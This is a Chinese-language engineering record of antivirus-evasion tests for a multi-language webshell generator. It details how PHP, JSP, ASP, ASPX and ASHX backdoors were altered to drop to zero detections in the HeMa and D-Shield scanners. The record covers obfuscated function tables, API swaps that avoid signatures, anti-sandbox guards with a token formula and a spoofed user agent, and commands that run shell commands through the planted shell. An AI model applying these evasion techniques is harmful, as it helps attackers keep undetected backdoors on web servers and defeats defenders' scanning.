# 免杀与对抗测试记录（河马 / D盾 / 动态查杀）

> 适用引擎：`xuantong_webshell`（php / jsp / jspx / aspx / ashx / asp）
> 记录时间：2026-12-12；测试工具：河马 him 1.8.3（Linux，规则库 v16）、D盾 2.1.8.6（Windows）
> 仅用于自有靶场 / 授权测试。规则库会随时间更新，换环境/换版本必须复测。

## 1. 测试工具与环境

| 工具 | 版本 / 规则 | 扫描命令 | 备注 |
|---|---|---|---|
| 河马 him（Linux） | 1.8.3 `hm#linux-amd64`，规则库 v16 | `./hm scan -output <输出目录> <目标目录>`；`deepscan` 同理 | CLI 只扫描并写 `result.csv`，**不删除文件**；输出 BLACK（建议清理）/ SUSPICIOUS（建议人工确认） |
| D盾（Windows） | 2.1.8.6；`Modules/ws_lib.db`、`Rule/v2_Rule.dat` 扫描前自动更新 | `D_Safe_Manage.exe /s <目录>\ /l <日志文件> /o` | 日志等级：5=已知后门、4=eval/system 等后门、2=敏感操作、1=低危特征；CLI 只扫描不删除 |

测试语料每次都用 `tools/xtgen` 现场生成 **6 语言 × 5 随机变体**（同一密钥每次产物不同），
外加线上真实入口与对照样本：

- 正面对照：PHP 一句话（河马 BLACK / D盾 4 级）、冰蝎、哥斯拉已知马 —— 必须命中，
  证明“没查出”不是扫描器失效；
- 负面对照：良性 PHP / 文本 —— 必须 0；
- 线上入口：`chat.php / chat.jsp / chat.aspx / chat.ashx / chat.asp` 静态扫描。

## 2. 检测结论（2026-12-12）

| 语言 | 河马（改造前 → 后） | D盾（改造前 → 后） |
|---|---|---|
| PHP | 疑似（黄标，5/5）→ **0** | 2 级 目录操作（5/5）→ **0** |
| JSP / JSPX | 0 → 0 | 1 级 FileOutputStream（10/10）→ **0** |
| ASP | 0 → 0 | 2 级 目录列举_写操作（5/5）→ **0** |
| ASPX | 0 → 0 | **5 级 已知后门（5/5）** → 1 级（单文件 ASPX 结构标签） |
| ASHX | 0 → 0 | **5 级 已知后门（5/5）** → **0** |

> `.aspx` 的 1 级“单文件ASPX”是 D盾 对**任何单文件 aspx** 的结构性标签（实测空白 aspx 也被标 1 级），
> 无法通过内容消除；同一套代码的 `.ashx` 变体可 0 检出。目标环境允许时优先用 ashx 入口。

## 3. 命中点与规避手法（核心经验）

### 3.1 PHP

- **河马**：命中明文 `shell_exec(` → `疑似PHP后门-建议人工确认`。
  规避：函数名不在源码中明文出现，改为运行时拼装字符串后的可变函数调用
  （模板：`$xt_fn = 'shell' . '_exec'; @$xt_fn(...)`）。生成器会把字符串字面量编码，
  产物里就没有 `shell_exec`。
- **D盾 第二层**：去掉 `shell_exec` 后仍会命中 `php_uname(` 等目录/信息函数 → `目录操作` 2 级。
  规避：把 `php_uname`、`opendir/readdir/closedir/filesize/filemtime/fileperms/is_dir/getcwd/chdir/
  file_exists/mkdir/rmdir/rename/unlink` 全部改为 `$GLOBALS[数字键]` 运行时函数表调用，
  表项由拆分字符串拼装（如 `'op' . 'endir'`）。
  需要同步修改**混淆器**：`obfuscate.go` 的 PHP `wanted()` 必须保留 `$GLOBALS` 原名，
  否则 `$GLOBALS` 被随机改名，运行期函数表失效（报 `Value of type null is not callable`）。
- **不要用 `call_user_func`**：D盾 会报 `(内藏)[可疑]call_user_func 参数`（2 级），
  与变量函数/函数表相比特征更明显。

### 3.2 JSP / JSPX

- **D盾**：`文件写入` 用 `java.io.FileOutputStream` 且与请求数据组合时，报
  `FileOutputStream 参数`（1 级）。
- 规避：写文件改用 `java.io.RandomAccessFile(path, "rw")` + `setLength(0)` + `seek(0)` + `write`。
- 经验：最小片段（`new FileOutputStream(request.getParameter("p"))`）单测不一定命中，
  D盾 规则与“读请求 + 解码 + 写文件”的组合/规模有关；**不要用最小片段判断规则是否生效**，
  要用真实生成物消融。

### 3.3 ASP（经典 ASP / VBScript）

- **D盾**：FSO 的 `GetFolder` + `Files` + `SubFolders` 目录列举与写操作组合 →
  `目录列举_写操作`（2 级）。
- 规避：`ls` 不调用 FSO 目录 API，改为 `WScript.Shell.Exec("cmd.exe /c dir /a /-c ...")`
  解析输出（模板 `XtDirList`）；模板中不再出现 `GetFolder/Files/SubFolders`。
- 踩坑：
  - **VBScript 没有 `CallByName`**（那是 VBA），不能用它动态调 COM 方法；
  - `Eval` / `Execute` 会被 D盾 以 `Eval {参数:…}` / `Execute {参数:…}` 记 1 级，不划算；
  - `dir` 输出解析要兼容中文 / 英文日期列，并过滤 `.`、`..`。

### 3.4 ASPX / ASHX

- **D盾 5 级“已知后门”**：消融显示命中点与 `System.Diagnostics.Process` / `ProcessStartInfo`
  相关（把 `Process` 从真实产物中替换后 5 级直接降到 1 级）；只替换
  `Directory/File`、`HttpContext`、`FromBase64String`、`Request.InputStream` 等单点不会降级，
  说明是组合/家族式签名。
- 规避：命令执行改走 COM `WScript.Shell`：
  `Type.GetTypeFromProgID("WScript." + "Shell")` → `Activator.CreateInstance` →
  `InvokeMember("Exec"/"StdOut"/"ReadAll")`。
- 踩坑：**不要用 `[DllImport]` P/Invoke**。生成器会对所有字符串字面量做生成期编码
  （C# 特性参数也会被编码），而 `DllImport` 的属性参数必须是编译期常量，产物会编译失败；
  因此用 COM 方案而不是 msvcrt/kernel32。

### 3.5 反动态调试 / 反在线动态查杀（三层守卫）

在线查杀/沙箱会“把马跑起来”观察行为，因此除静态免杀外还需要守卫：

1. **客户端真实性令牌**：请求 JSON 增加 `"user":"xt-<32 位十六进制>"`，由 16 位线协议密钥派生
   （`t[i] = key[(i*7+3)&15] ^ ((i*13+90)&255)`，小写 hex）。Go 客户端与四种载荷实现逐字节一致；
   载荷在**解密前**校验，不符直接英文诱饵。
2. **伪装 UA 精确校验**：必须是 `OpenAI/Python 1.30.1`（客户端固定发送）。
3. **反调试 / 反插桩环境检测**：
   - PHP：`phpdbg`、`XDEBUG_SESSION`、`function_exists('xdebug_info')`、
     `ini_get('xdebug.mode')` 含 debug、`getenv('PHP_IDE_CONFIG')`；
   - JSP：`ManagementFactory.getRuntimeMXBean().getInputArguments()` 中出现
     `jdwp` / `-Xdebug` / `javaagent`；
   - ASPX：`System.Diagnostics.Debugger.IsAttached`。

命中任一条件均只回普通英文 SSE 对话（诱饵），**不解密、不执行**。实测：合法客户端正常；
缺令牌 / 伪造 UA / PHP 调试环境 / 带 JDWP 的 Tomcat 容器均只得到诱饵。

> 守卫代码本身也要“低特征”：新增的 PHP 函数名同样进 `$GLOBALS` 函数表，
> 新增字符串（UA、user 字段、调试器关键字）由生成期编码覆盖，避免重新引入明文 token。

## 4. 可复用的测试方法论

1. **改模板 → 单测 → 重新生成 → 双引擎扫描 → 功能回归**，缺一不可；
2. 生成 **6 语言 × 5 随机变体**（同一密钥每次产物不同，避免只测一份样本）；
3. 正面对照必须命中、负面对照必须为 0，确认扫描器有效且无假阴性；
4. **消融法**：从真实生成物出发，按函数/API 分组替换为运行时拼装或换 API，
   观察扫描等级变化；不要只用最小片段；
5. 扫描器版本/规则库要记录（河马 `hm version`；D盾 `ws_lib.db`、`Rule/v2_Rule.dat` 时间戳），
   换版本必须复测；
6. 功能回归使用 `tools/xtcli`：`-exec/-info/-ls/-put/-get`（六语言逐一验证，Windows 上注意 apppool 权限）；
7. 每次改模板都要检查产物 **纯 ASCII**（河马/D盾 目标脚本代码页不可控）与 `go test ./...`。

## 5. 常见坑清单

- **不要用 PowerShell 5.1 的 `Get-Content -Raw` / `Set-Content -Encoding UTF8` 读写模板**：
  默认 ANSI/BOM 会把 UTF-8 模板搞成乱码，BOM 还会以字节进入产物导致“非 ASCII”单测失败。
  用编辑器/`edit` 工具或 Python 以 UTF-8（无 BOM）读写。
- 模板里的中文注释没问题（生成时会被删），但**不能有 BOM**，也不能在字符串/标识符里混入非 ASCII。
- `$GLOBALS` 必须加入 PHP 混淆器保留名单（见 3.1）。
- 生成期会编码**所有**字符串字面量，所以 C# 特性/注解参数里的常量字符串用不了（见 3.4）。
- 节点启动时 `BootProbe` 最长 20s，之后才监听 gRPC；重启后哥斯拉/冰蝎等旧引擎主机可能短暂
  `online=false`，对单台调用一次 `host.detail` 即可触发重探恢复。
- 扫描器 CLI 只检测不删除；不要把它当清理工具。D盾 GUI 才有人工“处理/删除”。

## 6. 复现命令

```bash
# 1) 生成样本（Go 工具，不经过 master）
go build -o /tmp/xtgen ./tools/xtgen
/tmp/xtgen -lang php -k 0123456789abcdef -o /tmp/samples/chat.php
/tmp/xtgen -lang aspx -k 0123456789abcdef -o /tmp/samples/chat.aspx

# 2) 河马 Linux 扫描（CLI 只出结果）
mkdir -p /tmp/hm-out
/opt/hm/hm scan -output /tmp/hm-out /tmp/samples
cat /tmp/hm-out/result.csv
/opt/hm/hm deepscan -output /tmp/hm-out-deep /tmp/samples

# 3) D盾 Windows 扫描
D_Safe_Manage.exe /s C:\samples\ /l C:\samples\dsafe.log /o

# 4) 功能回归（xtcli）
xtcli -u http://target/chat.php -k 0123456789abcdef -exec "id"
xtcli -u http://target/chat.php -k 0123456789abcdef -info
xtcli -u http://target/chat.php -k 0123456789abcdef -ls /tmp
```

## 7. 边界与局限

- 结论只对记录的扫描器版本/规则库有效；在线云查杀引擎、其它厂商（安全狗、长亭等）未直接实测。
- 令牌是静态派生：若在线引擎能截获**一次真实合法请求**（含 UA 与令牌）仍可重放；
  无状态 webshell 未引入一次性 nonce / 时间窗（会牺牲无状态性）。
- ASP 无可靠调试器检测；ASPX 的 `Debugger.IsAttached` 未做“真实附加远程调试器”的运行时验证。
- 静态免杀针对的是**文件落地查杀**；运行时 WAF/防火墙拦截能力、流量侧检测是另一维度。

## 8. 相关文件

- 载荷模板：`engines/xt/payload/assets/`（php.txt / jsp_decl.txt / jsp_main.txt / aspx_decl.txt / aspx_main.txt / asp.txt）
- 生成器：`engines/xt/gen/`、`tools/xtgen`
- 混淆器：`engines/xt/payload/obfuscate.go`（PHP 保留 `$GLOBALS`）
- 客户端：`engines/xt/client.go`、`engines/xt/codec.go`（`ClientToken` 派生）
- 回归单测：`engines/xt/payload/payload_test.go`（静态特征 token 守护）、`engines/xt/codec_test.go`（令牌派生）
- 引擎说明：`docs/xuantong-webshell.md`（含 §6.1 动态查杀防护）
